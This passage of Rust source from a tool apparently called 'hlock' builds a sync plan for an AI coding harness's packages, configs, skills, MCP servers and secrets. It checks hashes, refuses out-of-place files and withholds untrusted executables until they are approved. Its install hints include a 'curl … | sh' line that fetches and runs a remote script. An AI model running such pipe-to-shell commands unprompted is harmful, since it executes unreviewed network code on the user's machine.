                    id, kind: "package".into(), title, status: "manual".into(),
                    reason: format!("no deterministic {installer} install for {pkg}; run it by hand, or let the meta harness: `hlock meta run install`"),
                    ..Default::default()
                });
                continue;
            };
            let tool_ok = ctx.which(&argv[0]).is_some() || argv[0] == "sudo";
            // `apt` needs root, so it's a guided manual step; the user-level installers run
            // automatically once approved with --install
            let apt = installer == "apt";
            let run = !apt && tool_ok && opts.install;
            let reason = if apt {
                "installs system packages (needs root); run it, or let the meta harness: `hlock meta run install`".into()
            } else if !tool_ok {
                format!("needs `{}`, which isn't on PATH", argv[0])
            } else {
                "package installs run only with --install".into()
            };
            steps.push(Step {
                id, kind: "package".into(), title,
                status: if run { "auto" } else { "manual" }.into(),
                reason,
                action: run.then(|| Action::Run { argv: argv.clone(), env: BTreeMap::new() }),
                command: Some(shell_join(&argv)),
                verify: None,
                ..Default::default()
            });
        }
    }
    // pinned binary downloads: verified against sha256, placed by a human (hlock won't
    // write an unknown binary into an absolute path by itself)
    for b in &lock.environment.binaries {
        let id = format!("env:binary:{}", b.path);
        let title = format!("Install binary {}", b.path);
        let ok = std::fs::read(&b.path).map(|d| crate::hash::sha256_bytes(&d) == b.sha256).unwrap_or(false);
        let cmd = format!("curl -fsSL {} -o {}.tmp && echo '{}  {}.tmp' | shasum -a 256 -c - && install {}.tmp {}", b.url, b.path, b.sha256, b.path, b.path, b.path);
        steps.push(Step {
            id, kind: "package".into(), title,
            status: if ok { "satisfied" } else { "manual" }.into(),
            reason: if ok {
                "matches the lock".into()
            } else {
                format!("pinned by sha256 {}…; hlock won't download it to {}; install it by hand, or let the meta harness: `hlock meta run install`", &b.sha256[..12], b.path)
            },
            command: (!ok).then_some(cmd),
            verify: Some(format!("echo '{}  {}' | shasum -a 256 -c -", b.sha256, b.path)),
            ..Default::default()
        });
    }
    steps
}

// --------------------------------------------------------------------------- //
// Planning
// --------------------------------------------------------------------------- //

/// Build the sync plan for a lock. Nothing is changed.
pub fn plan(lock: &Lockfile, lock_path: &Path, reg: &Registry, ctx: &Ctx, opts: &SyncOptions) -> Result<Plan> {
    let profile = reg.require_harness(&lock.harness.name)?;
    if profile.is_app() && opts.docker.is_some() {
        return Err(Error::Profile(format!("{} is a desktop app, and can't run in a container", profile.name)));
    }
    // a prefix the user named: also-apps are left out of it (they'd be written for real)
    let explicit_prefix = opts.prefix.is_some() && !opts.default_prefix;
    let opts = &isolated(profile, opts, lock_path, ctx);
    let (t, mode, isolation) = target_ctx(profile, ctx, opts);
    let root = profile.config_root(&t);
    let prefix = opts.prefix.as_ref().filter(|_| mode == "prefix").map(|p| pretty(&if p.is_absolute() { p.clone() } else { ctx.cwd.join(p) }, ctx));
    let env = opts.prefix.as_ref().filter(|_| mode == "prefix").map(|p| env_dir(profile, p, ctx));
    let (sync_cmd, _) = Plan { mode: mode.clone(), prefix: prefix.clone(), ..Default::default() }.commands();
    let lock_dir = lock_dir_of(lock_path, ctx);
    let docker = mode == "docker";
    let mut steps: Vec<Step> = Vec::new();
    let mut missing_secrets: BTreeSet<String> = BTreeSet::new();
    let mut all_secrets: BTreeSet<String> = BTreeSet::new();

    // ---- harness ----
    if (profile.kind == "cli" || profile.is_app()) && !docker {
        let probe = probe_harness(profile, ctx);
        let want = lock.harness.version.as_deref();
        let bin = profile.binaries.first().cloned().unwrap_or_default();
        let verify = Some(if profile.is_app() { format!("hlock harness show {}", profile.id) } else { format!("{bin} {}", profile.version.args.join(" ")) });
        // an app updates itself, and installers only offer its current version: any is fine
        let matches = probe.installed && (want.is_none() || probe.version.as_deref() == want || profile.is_app());
        if matches {
            let reason = match (want, probe.version.as_deref()) {
                (Some(w), Some(v)) if w != v => format!("installed {v}; the lock pins {w}, and {} updates itself", profile.name),
                _ => "installed".into(),
            };
            steps.push(Step {
                id: "harness".into(),
                kind: "harness".into(),
                title: format!("{} {}", profile.name, probe.version.clone().unwrap_or_default()),
                reason,
                ..Default::default()
            });
        } else if profile.is_app() {
            // casks are macOS-only; elsewhere `brew` exists but can't install an app
            let methods: Vec<crate::profiles::InstallMethod> = profile.install.iter().filter(|m| m.method != "brew-cask" || ctx.os() == "macos").cloned().collect();
            let source = lock.harness.source.as_deref().filter(|s| !s.starts_with("brew-cask") || ctx.os() == "macos");
            let mut s = install_step("harness".into(), "harness", &profile.name, None, source, &methods, opts, verify, ctx);
            s.reason = s.reason.replace("; Homebrew installs the current version, which may differ from the pin", "").replace(&format!("{} is installed by hand", profile.name), "a download, installed by hand");
            if let Some(w) = want {
                s.title = format!("Install {}", profile.name);
                s.reason = format!("{}{}installs the current version; the lock pins {w}", s.reason, if s.reason.is_empty() { "" } else { "; " });
            }
            steps.push(s);
        } else {
            let mut s = install_step("harness".into(), "harness", &profile.name, want, lock.harness.source.as_deref(), &profile.install, opts, verify, ctx);
            if probe.installed {
                s.title = format!("Install {} {} (found {})", profile.name, want.unwrap_or("?"), probe.version.unwrap_or_else(|| "?".into()));
            }
            steps.push(s);
        }
    }

    // ---- plugins and packages ----
    let harness_env = isolation.clone();
    for n in &lock.native {
        if let Some(mut s) = native_step(n, profile, &t, &root, harness_env.clone(), opts, ctx) {
            // a plugin runs code: from someone else's lock, install it only when asked
            if lock.pulled.is_some() && !opts.install && s.status == "auto" {
                s.status = "manual".into();
                s.reason = "the lock was pulled from someone else; plugin installs run only with --install".into();
                s.action = None;
            }
            steps.push(s);
        }
    }

    // ---- config files ----
    for c in &lock.config {
        let Some(target) = profile.file_path(&c.id, &t) else { continue };
        let display = pretty(&target, ctx);
        let Some(vend) = &c.vendored else {
            if c.restore == "record" {
                let ok = std::fs::read(&target).map(|b| Some(crate::hash::sha256_bytes(&b)) == c.digest).unwrap_or(false);
                steps.push(Step {
                    id: format!("config:{}", c.id),
                    kind: "config".into(),
                    title: format!("Check {}", c.path),
                    status: if ok { "satisfied" } else { "manual" }.into(),
                    reason: if ok { "matches the lock".into() } else { "project file differs from the lock; it comes from the repo, so update it there".into() },
                    optional: !ok,
                    ..Default::default()
                });
            }
            continue;
        };
        let Some(vendored) = vendored_path(&lock_dir, vend) else {
            steps.push(refused(format!("config:{}", c.id), "config", format!("Restore {}", c.path), format!("its vendored copy {vend:?} isn't a path inside the lock's directory")));
            continue;
        };
        // a file the profile restores by pointer is only written at those pointers: a lock
        // can't widen that to the whole file, or to keys the profile doesn't name
        if let Some(spec) = profile.files.get(&c.id).filter(|f| f.restore == "pointers") {
            let stray: Vec<&String> = c.pointers.iter().filter(|p| !spec.pointers.iter().any(|q| p == &q || p.starts_with(&format!("{q}/")))).collect();
            if c.pointers.is_empty() || !stray.is_empty() {
                let what = if c.pointers.is_empty() { "the whole file".to_string() } else { stray.iter().map(|s| s.as_str()).collect::<Vec<_>>().join(", ") };
                steps.push(refused(format!("config:{}", c.id), "config", format!("Restore {}", c.path), format!("the lock restores {what}, but {} restores only {} of this file", profile.name, spec.pointers.join(", "))));
                continue;
            }
        }
        let fmt = if c.pointers.is_empty() { if c.format == "jsonc" { "json" } else { c.format.as_str() } } else { "json" };
        let edited = c.digest.as_ref().is_some_and(|want| read_config(&vendored, fmt).ok().flatten().is_none_or(|d| &crate::hash::content_hash(&d) != want));
        let edited = edited.then(|| format!("its vendored copy {vend} doesn't match its digest in the lock: it was edited after it was pinned (hlock audit shows it)"));
        if let Some(why) = edited.or_else(|| hidden(&vendored, vend, c.scan.as_deref(), opts)) {
            steps.push(Step { id: format!("config:{}", c.id), kind: "config".into(), title: format!("Restore {}", c.path), status: "manual".into(), reason: why, ..Default::default() });
            continue;
        }
        let fallback = (mode == "prefix").then(|| profile.file_path(&c.id, ctx)).flatten();
        let env_ref = opts.inject.then(|| profile.files.get(&c.id).and_then(|f| f.env_ref.clone())).flatten();
        let resolve = resolver(ctx);
        let Desired { doc: desired, missing, placeholders, .. } = desired_config(&vendored, &c.format, &c.pointers, &target, fallback.as_deref(), &resolve, env_ref.as_deref())?;
        all_secrets.extend(placeholders);
        missing_secrets.extend(missing.iter().cloned());
        // hlock's decider hooks are written by their own step, so they aren't drift here
        let actual = read_config(&target, &c.format).ok().flatten().map(|mut a| {
            crate::decide::strip_hooks(&mut a);
            a
        });
        let same = match (&actual, c.pointers.is_empty()) {
            (Some(a), true) => a == &desired,
            (Some(a), false) => c.pointers.iter().all(|p| a.pointer(p) == desired.pointer(p)),
            (None, _) => false,
        };
        let what = if c.pointers.is_empty() { display.clone() } else { format!("{} {}", display, c.pointers.join(",")) };
        let step_id = if c.pointers.is_empty() { format!("config:{}", c.id) } else { format!("config:{}#{}", c.id, c.pointers.join(",")) };
        steps.push(Step {
            id: step_id,
            kind: "config".into(),
            title: if same { what } else if actual.is_some() { format!("Update {what}") } else { format!("Write {what}") },
            status: if same { "satisfied" } else { "auto" }.into(),
            reason: if same { "matches the lock".into() } else if actual.is_some() { "the current file is kept as .hlock-bak".into() } else { String::new() },
            action: (!same).then(|| Action::WriteConfig { path: target.clone(), vendored, format: c.format.clone(), pointers: c.pointers.clone(), fallback, env_ref }),
            ..Default::default()
        });
    }

    // ---- skills ----
    let write_dir = profile.skills.write.as_ref().map(|w| expand(w, &root, &t));
    // where a lock may put a skill: under the harness's skill directories
    let skill_dirs: Vec<PathBuf> = write_dir.iter().cloned().chain(profile.skills.dirs.iter().map(|d| expand(d, &root, &t))).collect();
    let mut locked_skill_dirs = BTreeSet::new();
    for s in &lock.skill {
        if matches!(s.origin.as_str(), "harness-builtin" | "bundled") {
            continue; // provided by the harness / its plugins
        }
        let Some(path) = &s.path else { continue };
        if !fsutil::plain_name(&s.name) {
            steps.push(refused(format!("skill:{}", s.name), "skill", format!("Skill {:?}", s.name), "its name isn't a plain directory name".into()));
            continue;
        }
        let mut dest = expand(path, &root, &t);
        let outside_root = !path.starts_with("{root}") && (path.starts_with('~') || Path::new(path).is_absolute());
        if mode != "home" && outside_root {
            if let Some(w) = &write_dir {
                dest = w.join(&s.name);
            }
        }
        if !under_any(&dest, &skill_dirs) {
            steps.push(refused(format!("skill:{}", s.name), "skill", format!("Skill {} → {}", s.name, pretty(&dest, ctx)), format!("{path} is outside {}'s skill directories", profile.name)));
            continue;
        }
        locked_skill_dirs.insert(dest.clone());
        let ok = dest.join("SKILL.md").is_file() && Some(skill_digest(&dest, s)) == s.digest;
        let shown = pretty(&dest, ctx);
        let mut step = Step { id: format!("skill:{}", s.name), kind: "skill".into(), title: format!("{} → {shown}", s.name), ..Default::default() };
        if ok {
            step.reason = "matches the lock".into();
        } else if s.dep.declared && s.dep.commit.is_some() {
            // a declared dependency is fetched at its commit, never vendored
            step = fetch_dep_step(step, crate::deps::Entry::Skill(s.clone()), dest, &lock_dir, lock, ctx, opts);
        } else if let Some(v) = &s.vendored {
            let refuse = |from: &Path| tampered(from, s.digest.as_ref()).or_else(|| hidden(from, v, s.scan.as_deref(), opts)).or_else(|| crate::trust::unlisted_scripts(&s.name, s.scripts.as_ref(), from));
            match vendored_path(&lock_dir, v) {
                Some(from) if refuse(&from).is_some() => {
                    step.status = "manual".into();
                    step.title = format!("Copy skill {} → {shown}", s.name);
                    step.reason = refuse(&from).unwrap_or_default();
                }
                Some(from) => {
                    step.status = "auto".into();
                    step.title = format!("Copy skill {} → {shown}", s.name);
                    step.action = Some(Action::CopyDir { from, to: dest });
                }
                None => {
                    step.status = "manual".into();
                    step.reason = format!("its vendored copy {v:?} isn't a path inside the lock's directory; refusing to copy it");
                }
            }
        } else if let Some(src) = s.source.as_deref().and_then(|x| x.strip_prefix("git+")) {
            let (url, commit, sub) = split_git_source(src);
            let has_git = ctx.which("git").is_some();
            step.title = format!("Fetch skill {} from {url}@{}", s.name, fsutil::prefix_chars(commit, 10));
            step.command = Some(format!("git clone -- {} <clone> && git -C <clone> checkout {}  # then copy {}", fsutil::shell_quote(url), fsutil::shell_quote(commit), fsutil::shell_quote(sub)));
            match git_source_problem(url, commit, sub) {
                Some(why) => {
                    step.status = "manual".into();
                    step.reason = why;
                    step.command = None;
                }
                None => {
                    step.status = if has_git { "auto" } else { "manual" }.into();
                    step.reason = if has_git { String::new() } else { "needs git".into() };
                    step.action = has_git.then(|| Action::GitSkill { url: url.into(), commit: commit.into(), subpath: sub.into(), to: dest, name: s.name.clone(), scripts: s.scripts.clone() });
                }
            }
        } else {
            step.status = "manual".into();
            step.reason = if s.origin == "first-party" { "project skill missing or changed; it comes from the repo".into() } else { "no vendored copy or source to fetch it from".into() };
        }
        steps.push(step);
    }
    if opts.exact {
        if let Some(w) = &write_dir {
            for d in std::fs::read_dir(w).into_iter().flatten().flatten() {
                let p = d.path();
                if p.join("SKILL.md").is_file() && !locked_skill_dirs.contains(&p) {
                    steps.push(Step {
                        id: format!("skill-extra:{}", d.file_name().to_string_lossy()),
                        kind: "skill".into(),
                        title: format!("Remove skill {} (not in the lock)", d.file_name().to_string_lossy()),
                        status: "auto".into(),
                        reason: "--exact; moved aside to .hlock-bak".into(),
                        action: Some(Action::Remove { path: p }),
                        ..Default::default()
                    });
                }
            }
        }
    }

    // ---- instructions ----
    // where a lock may put an instruction file: exactly where the harness reads them
    let instruction_files: Vec<PathBuf> = profile.instructions.iter().map(|tpl| fsutil::normalize(&expand(tpl, &root, &t))).collect();
    // and, for a declared instruction file, the harness's rules directory
    let rules_dir = profile.rules.as_ref().map(|r| fsutil::normalize(&t.cwd.join(&r.dir)));
    for i in &lock.instructions {
        let dest = expand(&i.name, &root, &t);
        let id = format!("instructions:{}", i.name);
        // a declared file, or one the harness reads from its rules directory (a role's file)
        let in_rules = rules_dir.as_ref().is_some_and(|d| fsutil::normalize(&dest).parent() == Some(d.as_path()));
        if !instruction_files.contains(&fsutil::normalize(&dest)) && !in_rules {
            steps.push(refused(id, "instructions", format!("Write {}", pretty(&dest, ctx)), format!("{} isn't a file {} reads instructions from", i.name, profile.name)));
            continue;
        }
        let ok = std::fs::read(&dest).map(|b| Some(crate::hash::sha256_bytes(&b)) == i.digest).unwrap_or(false);
        let mut step = Step { id, kind: "instructions".into(), title: pretty(&dest, ctx), ..Default::default() };
        if ok {
            step.reason = "matches the lock".into();
        } else if i.dep.declared && i.dep.commit.is_some() {
            step = fetch_dep_step(step, crate::deps::Entry::Instructions(i.clone()), dest, &lock_dir, lock, ctx, opts);
        } else if let Some(v) = &i.vendored {
            match vendored_path(&lock_dir, v) {
                Some(from) if tampered(&from, i.digest.as_ref()).or_else(|| hidden(&from, v, i.scan.as_deref(), opts)).is_some() => {
                    step.status = "manual".into();
                    step.title = format!("Write {}", pretty(&dest, ctx));
                    step.reason = tampered(&from, i.digest.as_ref()).or_else(|| hidden(&from, v, i.scan.as_deref(), opts)).unwrap_or_default();
                }
                Some(from) => {
                    step.status = "auto".into();
                    step.title = format!("Write {}", pretty(&dest, ctx));
                    step.action = Some(Action::CopyFile { from, to: dest });
                }
                None => {
                    step.status = "manual".into();
                    step.reason = format!("its vendored copy {v:?} isn't a path inside the lock's directory; refusing to copy it");
                }
            }
        } else {
            step.status = "manual".into();
            step.optional = true;
            step.reason = "project instruction file differs from the lock; it comes from the repo".into();
        }
        steps.push(step);
    }

    // ---- subagents, scripts, middleware: each where the harness reads it ----
    let dirs_of = |spec: Option<&crate::profiles::ComponentDirs>| -> (Vec<PathBuf>, Vec<PathBuf>) {
        let dirs = spec.map(|s| s.dirs.iter().chain(s.write.iter()).map(|d| fsutil::normalize(&expand(d, &root, &t))).collect()).unwrap_or_default();
        let files = spec.map(|s| s.files.iter().map(|f| fsutil::normalize(&expand(f, &root, &t))).collect()).unwrap_or_default();
        (dirs, files)
    };
    let scripts_dir = fsutil::normalize(&t.cwd.join(crate::components::SCRIPTS_DIR));
    let kinds: [(&str, &Vec<crate::lockfile::FileComponent>, (Vec<PathBuf>, Vec<PathBuf>)); 3] = [
        ("subagent", &lock.subagent, dirs_of(profile.subagents.as_ref())),
        ("script", &lock.script, (vec![scripts_dir], Vec::new())),
        ("middleware", &lock.middleware, dirs_of(profile.middleware.as_ref())),
    ];
    for (kind, items, (dirs, files)) in kinds {
        for c in items.iter() {
            let id = format!("{kind}:{}", c.name);
            let dest = fsutil::normalize(&expand(&c.path, &root, &t));
            let allowed = files.contains(&dest) || dest.parent().is_some_and(|p| dirs.iter().any(|d| d == p) || (kind == "script" && p.starts_with(&dirs[0])));
            if !allowed {
                let why = if dirs.is_empty() && files.is_empty() { format!("{} has no place for a {kind}", profile.name) } else { format!("{} isn't where {} reads a {kind}", c.path, profile.name) };
                steps.push(refused(id, kind, format!("Write {}", pretty(&dest, ctx)), why));
                continue;
            }
            let ok = std::fs::read(&dest).map(|b| Some(crate::hash::sha256_bytes(&b)) == c.digest).unwrap_or(false);
            let mut step = Step { id, kind: kind.into(), title: pretty(&dest, ctx), ..Default::default() };
            if ok {
                step.status = "satisfied".into();
                step.reason = "matches the lock".into();
            } else if let Some(v) = &c.vendored {
                match vendored_path(&lock_dir, v) {
                    Some(from) if tampered(&from, c.digest.as_ref()).or_else(|| hidden(&from, v, c.scan.as_deref(), opts)).is_some() => {
                        step.status = "manual".into();
                        step.title = format!("Write {}", pretty(&dest, ctx));
                        step.reason = tampered(&from, c.digest.as_ref()).or_else(|| hidden(&from, v, c.scan.as_deref(), opts)).unwrap_or_default();
                    }
                    Some(from) => {
                        step.status = "auto".into();
                        step.title = format!("Write {}", pretty(&dest, ctx));
                        step.action = Some(Action::CopyFile { from, to: dest });
                    }
                    None => {
                        step.status = "manual".into();
                        step.reason = format!("its vendored copy {v:?} isn't a path inside the lock's directory; refusing to copy it");
                    }
                }
            } else {
                step.status = "manual".into();
                step.optional = true;
                step.reason = format!("the project's {kind} differs from the lock; it comes from the repo");
            }
            steps.push(step);
        }
    }

    // ---- MCP launchers ----
    let mut launchers = BTreeSet::new();
    for tool in lock.tool.iter().filter(|x| x.kind == "mcp" && x.enabled != Some(false)) {
        if let Some(cmd) = &tool.command {
            let bin = Path::new(cmd).file_name().map(|b| b.to_string_lossy().into_owned()).unwrap_or_default();
            if launchers.insert(bin.clone()) && !docker {
                let ok = ctx.which(cmd).is_some();
                let users: Vec<&str> = lock.tool.iter().filter(|x| x.command.as_deref() == Some(cmd)).map(|x| x.name.as_str()).collect();
                let hint = match bin.as_str() {
                    "npx" | "node" | "npm" => Some("install Node.js: https://nodejs.org (or: brew install node)"),
                    "uvx" | "uv" => Some("curl -LsSf https://astral.sh/uv/install.sh | sh"),
                    "docker" => Some("install Docker: https://docs.docker.com/get-docker/"),
                    _ => None,
                };
                steps.push(Step {
                    id: format!("mcp:{bin}"),
                    kind: "mcp".into(),
                    title: format!("`{bin}` for MCP servers: {}", users.join(", ")),
                    status: if ok { "satisfied" } else { "manual" }.into(),
                    reason: if ok { "on PATH".into() } else { format!("`{bin}` isn't on PATH") },
                    command: (!ok).then(|| hint.map(str::to_string)).flatten(),
                    verify: Some(format!("{bin} --version")),
                    ..Default::default()
                });
            }
        }
        for v in tool.env.values().chain(tool.headers.values()) {
            all_secrets.extend(placeholders(v));
        }
    }

    // ---- declared MCP servers ----
    for tool in lock.tool.iter().filter(|x| x.kind == "mcp" && x.dep.declared && x.enabled != Some(false)) {
        steps.push(mcp_dep_step(tool, profile, &t, ctx, ""));
    }

    // ---- [target] also: the portable declared dependencies, in more harnesses ----
    let mut notes = Vec::new();
    for other in &opts.also {
        let Some(op) = reg.harness(other).filter(|p| p.id != profile.id) else {
            if reg.harness(other).is_none() {
                notes.push(format!("[target] also names {other:?}, which isn't a harness hlock knows"));
            }
            continue;
        };
        if op.is_app() && (docker || explicit_prefix) {
            notes.push(format!("{}: a desktop app reads only its own config, so it's left out of {}", op.name, if docker { "a container" } else { "a prefix" }));
            continue;
        }
        // an app is written where it reads, whatever the main harness's mode (§3.4 of specs/gui-apps.md)
        let (ot, _, _) = if op.is_app() { target_ctx(op, ctx, &SyncOptions::default()) } else { target_ctx(op, ctx, opts) };
        let tag = format!("{}: ", op.name);
        // an app has no project config: a project dependency goes into its user config
        let app_scope = |scope: &str, project_ok: bool| if op.is_app() && scope == "project" && !project_ok { "user".to_string() } else { scope.to_string() };
        let mut nowhere: BTreeSet<&str> = BTreeSet::new();
        for s in lock.skill.iter().filter(|s| s.dep.declared && s.enabled) {
            let scope = s.scope.as_deref().unwrap_or("project");
            let scope = &app_scope(scope, crate::deps::skill_dest(op, scope, &s.name, &ot).is_ok());
            if op.is_app() && crate::deps::skill_dest(op, scope, &s.name, &ot).is_err() {
                nowhere.insert("skills");
                continue;
            }
            match crate::deps::skill_dest(op, scope, &s.name, &ot) {
                Ok((dest, _)) => {
                    let ok = dest.join("SKILL.md").is_file() && Some(skill_digest(&dest, s)) == s.digest;
                    let mut step = Step { id: format!("also:{}:skill:{}", op.id, s.name), kind: "skill".into(), title: format!("{tag}{} → {}", s.name, pretty(&dest, ctx)), ..Default::default() };
                    if ok {
                        step.reason = "matches the lock".into();
                    } else if s.dep.commit.is_some() || s.vendored.is_none() {
                        step = fetch_dep_step(step, crate::deps::Entry::Skill(s.clone()), dest, &lock_dir, lock, ctx, opts);
                        step.title = format!("{tag}{}", step.title);
                    } else if let Some((v, from)) = s.vendored.as_deref().and_then(|v| Some((v, vendored_path(&lock_dir, v)?))) {
                        match tampered(&from, s.digest.as_ref()).or_else(|| hidden(&from, v, s.scan.as_deref(), opts)).or_else(|| crate::trust::unlisted_scripts(&s.name, s.scripts.as_ref(), &from)) {
                            Some(why) => {
                                step.status = "manual".into();
                                step.reason = why;
                            }
                            None => {
                                step.status = "auto".into();
                                step.action = Some(Action::CopyDir { from, to: dest });
                            }
                        }
                    }
                    steps.push(step);
                }
                Err(e) => notes.push(format!("{tag}skill {}: {e}", s.name)),
            }
        }
        for i in lock.instructions.iter().filter(|i| i.dep.declared) {
            let name = crate::deps::decl_name_of(i);
            let scope = &app_scope(&i.scope, crate::deps::instructions_dest(op, &i.scope, &name, &ot).is_ok());
            if op.is_app() && crate::deps::instructions_dest(op, scope, &name, &ot).is_err() {
                nowhere.insert("instruction files");
                continue;
            }
            match crate::deps::instructions_dest(op, scope, &name, &ot) {
                Ok((dest, _)) => {
                    let ok = std::fs::read(&dest).map(|b| Some(crate::hash::sha256_bytes(&b)) == i.digest).unwrap_or(false);
                    let mut step = Step { id: format!("also:{}:instructions:{name}", op.id), kind: "instructions".into(), title: format!("{tag}{}", pretty(&dest, ctx)), ..Default::default() };
                    if ok {
                        step.reason = "matches the lock".into();
                    } else if dest.is_file() && op.rules.is_none() {
                        step.status = "manual".into();
                        step.reason = format!("{} reads instructions only from this file, which already exists", op.name);
                    } else {
                        step = fetch_dep_step(step, crate::deps::Entry::Instructions(i.clone()), dest, &lock_dir, lock, ctx, opts);
                        step.title = format!("{tag}{}", step.title);
                    }
                    steps.push(step);
                }
                Err(e) => notes.push(format!("{tag}instructions {name}: {e}")),
            }
        }
        for tool in lock.tool.iter().filter(|x| x.kind == "mcp" && x.dep.declared && x.enabled != Some(false)) {
            let mut step = mcp_dep_step(tool, op, &ot, ctx, &tag);
            step.id = format!("also:{}:{}", op.id, step.id);
            // a server an app's config can't hold is the user's to add there; it doesn't hold up the main harness
            step.optional = op.is_app() && transport_problem(tool, op).is_some();
            steps.push(step);
        }
        if !nowhere.is_empty() {
            notes.push(format!("{tag}reads no {}, so those stay with {}", nowhere.into_iter().collect::<Vec<_>>().join(" or "), profile.name));
        }
        if lock.native.iter().any(|n| n.dep.declared) || lock.config.iter().any(|c| c.restore != "record") {
            notes.push(format!("{}: plugins, settings and hooks stay with {}; only skills, MCP servers and instruction files are installed here", op.name, profile.name));
        }
        if lock.evidence.trials > 0 {
            notes.push(format!("{}: the lock's evidence was measured on {}, not here", op.name, profile.name));
        }
    }

    // ---- runtimes and models ----
    let used: BTreeSet<(String, String)> = lock.llm.iter().filter_map(|l| l.runtime.clone().map(|r| (r, l.model.clone()))).collect();
    for rt in &lock.runtime {
        steps.extend(runtime_steps(rt, &used, reg, ctx, opts, docker));
    }

    // ---- deciders: hooks, keys, local models ----
    steps.extend(decider_steps(lock, lock_path, profile, reg, &t, ctx, opts, &sync_cmd));

    // ---- secrets ----
    for r in &lock.secret {
        if !all_secrets.contains(&r.name) {
            continue;
        }
        let missing = missing_secrets.contains(&r.name);
        let found = if docker || missing { None } else { secrets::lookup(&r.name, ctx) };
        let short = r.name.trim_start_matches(secrets::PREFIX);
        steps.push(Step {
            id: format!("secret:{}", r.name),
            kind: "secret".into(),
            title: if r.used_by.is_empty() { r.name.clone() } else { format!("{} ({})", r.name, r.used_by.join(", ")) },
            status: if missing && !docker { "manual" } else { "satisfied" }.into(),
            reason: if docker {
                format!("supplied when the container starts (`docker run -e` or /run/secrets/{})", r.name)
            } else if let Some(f) = found {
                format!("from the {}", f.source)
            } else if !missing {
                "kept the value already configured here".into()
            } else {
                "not set".into()
            },
            command: (missing && !docker).then(|| format!("hlock secret set {short}   # or export {}=…, then re-run {sync_cmd}", r.name)),
            ..Default::default()
        });
    }

    // ---- policy: a denied source, server, provider or harness stops the sync ----
    let policy = crate::policy::Policy::for_lock(lock_path, ctx)?;
    notes.extend(policy.enforce(policy.check_lock(lock), &pretty(lock_path, ctx))?);

    // ---- executables: nothing that runs is installed until it's trusted here ----
    let store = crate::trust::TrustStore::load(ctx)?;
    let mut executables = crate::trust::assess(lock, &lock_dir, Some(profile), ctx, &policy, &store);
    if opts.trust {
        for e in executables.iter_mut().filter(|e| e.status == "untrusted") {
            e.status = "trusted".into();
        }
    }
    let blocked = crate::trust::blocked_steps(&executables);
    for st in steps.iter_mut() {
        // `also:HARNESS:skill:x` installs what `skill:x` does, in another harness
        let base = st.id.strip_prefix("also:").and_then(|r| r.split_once(':')).map(|(_, b)| b).unwrap_or(&st.id);
        let Some(es) = blocked.get(base) else { continue };
        // only what would run is gated; a step refused for another reason keeps that reason
        if st.status != "auto" {
            continue;
        }
        let denied = es.iter().any(|e| e.status == "denied");
        let what: Vec<String> = es.iter().map(|e| format!("{} {}{}", e.kind, e.name, e.via.as_deref().map(|v| format!(" (via {v})")).unwrap_or_default())).collect();
        st.status = "manual".into();
        st.action = None;
        st.reason = if denied { format!("you denied {} on this machine (hlock trust to change that)", what.join(", ")) } else { format!("⚑ runs {}, not yet trusted: approve with hlock trust, or sync --trust", what.join(", ")) };
    }

    // ---- declared environment: the system and CLI tools the agent needs, installed for real ----
    steps.extend(env_steps(lock, opts, ctx));

    // ---- desktop apps: their own config is written only with --apps, and not while they run ----
    let (apps, reload) = gate_apps(&mut steps, profile, mode == "home", reg, ctx, opts);
    if profile.is_app() && !profile.unmanaged.is_empty() {
        let n = profile.unmanaged.len();
        notes.push(format!("not restored: {n} part{} of {} that live{} outside files hlock restores (hlock harness show {})", if n == 1 { "" } else { "s" }, profile.name, if n == 1 { "s" } else { "" }, profile.id));
    }

    Ok(Plan {
        harness: profile.id.clone(),
        harness_name: profile.name.clone(),
        binary: profile.binaries.first().cloned(),
        version: lock.harness.version.clone(),
        mode,
        root,
        isolation,
        prefix,
        env,
        steps,
        notes,
        executables,
        app: profile.is_app(),
        apps,
        reload,
    })
}

/// Where an action writes.
fn action_target(a: &Action) -> Option<&Path> {
    match a {
        Action::WriteConfig { path, .. } | Action::Remove { path } | Action::WriteHooks { path, .. } | Action::WriteFile { path, .. } => Some(path),
        Action::CopyDir { to, .. } | Action::CopyFile { to, .. } | Action::GitSkill { to, .. } | Action::FetchDep { to, .. } => Some(to),
        Action::WriteMcp { dest, .. } => Some(&dest.path),
        Action::Run { .. } => None,
    }
}

/// Whether a desktop app is running: `HLOCK_APPS_RUNNING` (profile ids, comma-separated)
/// when set, else `pgrep -x <process>`. Where that can't be asked, it isn't.
pub fn app_running(p: &HarnessProfile, ctx: &Ctx) -> bool {
    if let Some(list) = ctx.env.get("HLOCK_APPS_RUNNING") {
        return list.split(',').any(|id| id.trim() == p.id);
    }
    let Some(process) = p.app.as_ref().and_then(|a| a.process.as_deref()).filter(|n| fsutil::plain_token(n)) else { return false };
    let pgrep = Path::new("/usr/bin/pgrep");
    pgrep.is_file() && crate::profiles::run_capture(pgrep, &["-x".to_string(), process.to_string()], ctx, std::time::Duration::from_secs(5)).is_some()
}

/// Gate the steps that write a desktop app's own config, outside the project: without
/// `--apps` (or `--in-place`) they're manual, and while a `quit-to-write` app runs they're
/// manual whatever the flags. The main harness is gated only in `home` mode (a prefix is a
/// copy the app never reads); `[target] also` apps always are, and their gated steps are
/// optional so they don't hold up the main harness's sync. Returns the apps that need
/// `--apps`, and how each app that will be written picks up the change.
fn gate_apps(steps: &mut [Step], profile: &HarnessProfile, home: bool, reg: &Registry, ctx: &Ctx, opts: &SyncOptions) -> (Vec<String>, BTreeMap<String, String>) {
    let allowed = opts.apps || opts.in_place;
    let mut need: Vec<String> = Vec::new();
    let mut reload = BTreeMap::new();
    let mut running: BTreeMap<String, bool> = BTreeMap::new();
    for st in steps.iter_mut().filter(|st| st.status == "auto") {
        let also = st.id.strip_prefix("also:").and_then(|r| r.split_once(':')).map(|(id, _)| id);
        let app = match also {
            Some(id) => reg.harness(id).filter(|p| p.is_app()),
            None => Some(profile).filter(|p| p.is_app() && home),
        };
        let (Some(app), Some(target)) = (app, st.action.as_ref().and_then(action_target)) else { continue };
        if crate::capture::is_project_path(target, &app.config_root(ctx), ctx) {
            continue;
        }
        let is_running = *running.entry(app.id.clone()).or_insert_with(|| app.app.as_ref().is_some_and(|a| a.quit_to_write) && app_running(app, ctx));
        if is_running {
            st.reason = format!("{} is running and may overwrite the file; quit it, then run hlock sync --apps", app.name);
        } else if !allowed {
            st.reason = format!("{} reads only your own config; hlock sync --apps writes it", app.name);
            st.needs = Some("apps".into());
            if !need.contains(&app.name) {
                need.push(app.name.clone());
            }
        } else {
            if let Some(r) = app.app.as_ref().and_then(|a| a.reload.clone()) {
                reload.insert(app.name.clone(), r);
            }
            continue;
